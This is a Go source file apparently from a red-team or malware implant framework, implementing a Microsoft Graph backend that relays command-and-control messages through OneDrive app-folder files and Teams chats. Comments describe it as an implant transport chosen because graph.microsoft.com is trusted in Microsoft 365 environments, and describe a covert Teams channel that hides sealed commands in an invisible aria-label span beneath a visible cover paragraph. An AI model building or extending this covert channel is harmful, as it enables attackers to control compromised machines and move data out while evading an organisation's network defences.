package lots

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"net/http"
	"net/url"
	"strconv"
	"strings"
)

// MSGraphBackend relays messages through files in a OneDrive application folder
// via Microsoft Graph. Post uploads a small text file (one message per file);
// Read lists the folder and downloads each file's content. Traffic goes to
// graph.microsoft.com — trusted in any Microsoft-365 environment.
//
// Auth is an OAuth2 bearer token with Files.ReadWrite.AppFolder. Rest-gaps: the
// implant does not run the OAuth/device-code flow or refresh the token
// (operator provisions it); Read lists the first page of children only (no
// @odata.nextLink following); read files are not deleted (the Channel/Beacon
// dedup layer prevents reprocessing, at the cost of folder growth).
type MSGraphBackend struct {
	Token      string       // OAuth2 access token (Files.ReadWrite.AppFolder)
	Folder     string       // subfolder under the app root (default "rd")
	BaseURL    string       // API base (default https://graph.microsoft.com/v1.0)
	HTTPClient *http.Client // optional; defaults to the uTLS client
}

// NewMSGraphBackend builds a Graph backend writing under the app root folder.
func NewMSGraphBackend(token string) *MSGraphBackend {
	return &MSGraphBackend{Token: token, Folder: "rd", BaseURL: "https://graph.microsoft.com/v1.0"}
}

func (m *MSGraphBackend) Name() string { return "msgraph:" + m.folder() }

func (m *MSGraphBackend) client() *http.Client { return clientFor(m.HTTPClient, m.BaseURL) }

func (m *MSGraphBackend) folder() string {
	if m.Folder == "" {
		return "rd"
	}
	return m.Folder
}

// randName returns a random file name so concurrent posts don't collide.
func randName() string {
	var b [12]byte
	if _, err := rand.Read(b[:]); err != nil {
		return "msg"
	}
	return hex.EncodeToString(b[:]) + ".txt"
}

func (m *MSGraphBackend) Post(ctx context.Context, content string) error {
	u := m.BaseURL + "/me/drive/special/approot:/" + m.folder() + "/" + randName() + ":/content"
	_, err := doRaw(ctx, m.client(), http.MethodPut, u, "text/plain", bytes.NewReader([]byte(content)), bearer(m.Token, nil))
	return err
}

// PostChatMessage posts an HTML message to a Teams chat/thread via Graph
// (POST /chats/{id}/messages). It is the operator-side transport for the
// teamsc2 covert command channel: the htmlContent carries a visible cover
// paragraph plus an invisible span whose aria-label holds the sealed command.
// It satisfies teamsc2.Poster.
//
// Rest-gap: this requires a delegated token with ChatMessage.Send (app-only
// tokens cannot post chat messages), so the operator must provision an
// interactive/delegated token — the same manual-provisioning caveat as Post/Read.
func (m *MSGraphBackend) PostChatMessage(ctx context.Context, chatID, htmlContent string) error {
	u := m.BaseURL + "/chats/" + url.PathEscape(chatID) + "/messages"
	body := map[string]any{
		"body": map[string]any{
			"contentType": "html",
			"content":     htmlContent,
		},
	}
	return doJSON(ctx, m.client(), http.MethodPost, u, bearer(m.Token, nil), body, nil)
}

// ChatMessage is one Teams chat message returned by ReadChatMessages.
type ChatMessage struct {
	ID      string // Graph message id
	From    string // sender display name (empty for system/app messages)
	Created string // ISO-8601 createdDateTime
	Content string // body content (HTML or text per HTML)
	HTML    bool   // true if Content is HTML
}

// ReadChatMessages fetches the most recent `top` messages from a Teams chat via
// Graph (GET /chats/{id}/messages?$top=N). It is the read counterpart to
// PostChatMessage and backs the controller's `teams read`.
//
// OPSEC: unlike the covert receive path (the rascal tailing Teams' LOCAL log
// with zero inbound traffic), this is an ordinary operator→graph.microsoft.com
// API call — benign-looking but NOT covert (it appears as operator-originated
// Graph traffic). It is an operator convenience for inspecting a bound chat.
//
// Rest-gaps: needs a delegated token with Chat.Read/ChatMessage.Read (app-only
// tokens cannot read chat messages — same manual-provisioning caveat as
// Post/Read/PostChatMessage); returns the first page only (no @odata.nextLink
// following).
func (m *MSGraphBackend) ReadChatMessages(ctx context.Context, chatID string, top int) ([]ChatMessage, error) {
	if top <= 0 {
		top = 20
	}
	u := m.BaseURL + "/chats/" + url.PathEscape(chatID) + "/messages?$top=" + strconv.Itoa(top)
	var resp struct {
		Value []struct {
			ID              string `json:"id"`
			CreatedDateTime string `json:"createdDateTime"`
			From            struct {
				User struct {
					DisplayName string `json:"displayName"`
				} `json:"user"`
			} `json:"from"`
			Body struct {
				ContentType string `json:"contentType"`
				Content     string `json:"content"`
			} `json:"body"`
		} `json:"value"`
	}
	if err := doJSON(ctx, m.client(), http.MethodGet, u, bearer(m.Token, nil), nil, &resp); err != nil {
		return nil, err
	}
	out := make([]ChatMessage, 0, len(resp.Value))
	for _, v := range resp.Value {
		out = append(out, ChatMessage{
			ID:      v.ID,
			From:    v.From.User.DisplayName,
			Created: v.CreatedDateTime,
			Content: v.Body.Content,
			HTML:    strings.EqualFold(v.Body.ContentType, "html"),
		})
	}
	return out, nil
}

func (m *MSGraphBackend) Read(ctx context.Context) ([]string, error) {
	listURL := m.BaseURL + "/me/drive/special/approot:/" + m.folder() + ":/children"
	var list struct {
		Value []struct {
			ID   string `json:"id"`
			Name string `json:"name"`
		} `json:"value"`
	}
	if err := doJSON(ctx, m.client(), http.MethodGet, listURL, bearer(m.Token, nil), nil, &list); err != nil {
		return nil, err
	}
	var out []string
	for _, item := range list.Value {
		if !strings.HasSuffix(item.Name, ".txt") {
			continue
		}
		data, err := doRaw(ctx, m.client(), http.MethodGet, m.BaseURL+"/me/drive/items/"+item.ID+"/content", "", nil, bearer(m.Token, nil))
		if err != nil {
			continue // skip a file that fails to download; try the rest
		}
		out = append(out, string(data))
	}
	return out, nil
}
